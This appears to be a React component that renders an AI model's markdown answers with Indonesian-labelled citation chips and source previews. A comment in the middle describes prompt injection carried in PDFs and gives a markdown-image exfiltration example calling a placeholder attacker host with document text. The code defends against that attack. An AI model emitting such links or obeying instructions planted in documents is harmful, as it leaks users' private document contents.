"use client";
import { useRef, useState, type ComponentProps, type ElementType, type ReactNode } from "react";
import Markdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import { Tooltip, TooltipContent, TooltipProvider, TooltipTrigger } from "@/components/ui/tooltip";
import { citationPreview, claimAround } from "@/lib/cite-highlight";
import { linkCitations, passagesOnPage, readCitationHref, type CitationSource } from "@/lib/citations";

// Renders Tag with fixed classes, dropping the hast `node` prop react-markdown passes in.
function styled<T extends ElementType>(Tag: T, className: string) {
  const Element = Tag as ElementType;
  function Styled({ node, ...props }: ComponentProps<T> & { node?: unknown }) {
    void node;
    return <Element className={className} {...props} />;
  }
  return Styled;
}

const components: Components = {
  p: styled("p", "mb-2 last:mb-0"),
  ul: styled("ul", "mb-2 list-disc space-y-1 pl-5 last:mb-0"),
  ol: styled("ol", "mb-2 list-decimal space-y-1 pl-5 last:mb-0"),
  h1: styled("h3", "mb-2 mt-3 text-base font-semibold first:mt-0"),
  h2: styled("h3", "mb-2 mt-3 text-base font-semibold first:mt-0"),
  h3: styled("h4", "mb-1 mt-3 font-semibold first:mt-0"),
  blockquote: styled("blockquote", "mb-2 border-l-2 border-line-strong pl-3 text-ink-2"),
  code: styled("code", "rounded bg-subtle px-1 py-0.5 font-mono text-[0.85em]"),
  pre: styled("pre", "mb-2 overflow-x-auto rounded-lg border border-line bg-subtle p-3 [&_code]:bg-transparent [&_code]:p-0"),
  table: ({ node, ...props }) => {
    void node;
    return (
      <div className="mb-2 overflow-x-auto">
        <table className="w-full border-collapse text-left text-xs" {...props} />
      </div>
    );
  },
  th: styled("th", "border border-line bg-subtle px-2 py-1 font-semibold"),
  td: styled("td", "border border-line px-2 py-1 align-top"),
};

// The answer sentence a citation chip sits in, read from the rendered block around it.
function claimOf(chip: HTMLElement) {
  const block = chip.closest("p, li, td, th, blockquote, h3, h4") ?? chip.parentElement;
  if (!block) return undefined;
  const before = document.createRange();
  before.setStart(block, 0);
  before.setEndBefore(chip);
  const after = document.createRange();
  after.setStartAfter(chip);
  after.setEnd(block, block.childNodes.length);
  return claimAround(before.toString(), after.toString()) || undefined;
}

// Model output is untrusted: a PDF can carry instructions that steer the answer. Raw HTML is
// dropped, URLs go through react-markdown's safe default (no javascript:), and images are not
// rendered at all, since ![](https://attacker/?q=<document text>) would leak data on load.
const chipClass =
  "mx-0.5 inline-flex items-center rounded border border-brand-line bg-brand-soft px-1.5 align-baseline font-mono text-[11px] font-semibold text-brand-ink transition-colors hover:bg-brand-tint";

type ChipProps = {
  page: number;
  document: number;
  sources?: CitationSource[] | null;
  onCite: (page: number, document: number, claim?: string) => void;
  children: ReactNode;
};

// A [hlm. N] chip. Hover or keyboard focus previews the source sentence; a click opens the
// viewer. Touch has no hover, so a tap goes straight to the viewer.
function CitationChip({ page, document, sources, onCite, children }: ChipProps) {
  const ref = useRef<HTMLButtonElement>(null);
  const [preview, setPreview] = useState<ReturnType<typeof citationPreview>>(null);
  const passages = passagesOnPage(sources ?? undefined, page, document);
  const label = document > 1 ? `Buka dokumen ${document} halaman ${page}` : `Buka halaman ${page} di dokumen`;

  const button = (
    <button ref={ref} type="button" onClick={(event) => onCite(page, document, claimOf(event.currentTarget))} aria-label={label} className={chipClass}>
      {children}
    </button>
  );
  if (passages.length === 0) return button;

  return (
    <Tooltip
      onOpenChange={(open) => {
        // Read the answer sentence only when needed: it walks the rendered DOM around the chip.
        if (open && ref.current) setPreview(citationPreview(passages, claimOf(ref.current)));
      }}
    >
      <TooltipTrigger asChild>{button}</TooltipTrigger>
      <TooltipContent side="top" className="max-w-xs border-line bg-surface text-left text-ink">
        {preview && (
          <>
            <p className="text-[13px] leading-relaxed">&ldquo;{preview.text}&rdquo;</p>
            <p className="mt-1.5 text-[11px] text-ink-3">
              {preview.matched ? "Kalimat sumber" : "Awal potongan sumber"}, {document > 1 ? `dok. ${document} ` : ""}hlm. {page}. Klik untuk membuka.
            </p>
          </>
        )}
      </TooltipContent>
    </Tooltip>
  );
}

type Props = {
  content: string;
  /** The answer's retrieved passages, for the hover preview on citation chips. */
  sources?: CitationSource[] | null;
  onCite?: (page: number, document: number, claim?: string) => void;
};

export default function MarkdownMessage({ content, sources, onCite }: Props) {
  const withCitations: Components = {
    ...components,
    a: ({ node, href, children, ...props }) => {
      void node;
      const citation = readCitationHref(href);
      if (citation && onCite) {
        return (
          <CitationChip page={citation.page} document={citation.document} sources={sources} onCite={onCite}>
            {children}
          </CitationChip>
        );
      }
      if (citation) return <span className="font-mono text-[11px] font-semibold text-brand-ink">{children}</span>;
      return (
        <a className="text-brand-ink underline underline-offset-2" target="_blank" rel="noopener noreferrer nofollow" href={href} {...props}>
          {children}
        </a>
      );
    },
  };

  return (
    <TooltipProvider delayDuration={250}>
      <div className="text-sm leading-relaxed break-words">
        <Markdown remarkPlugins={[remarkGfm]} components={withCitations} skipHtml disallowedElements={["img"]}>
          {linkCitations(content)}
        </Markdown>
      </div>
    </TooltipProvider>
  );
}
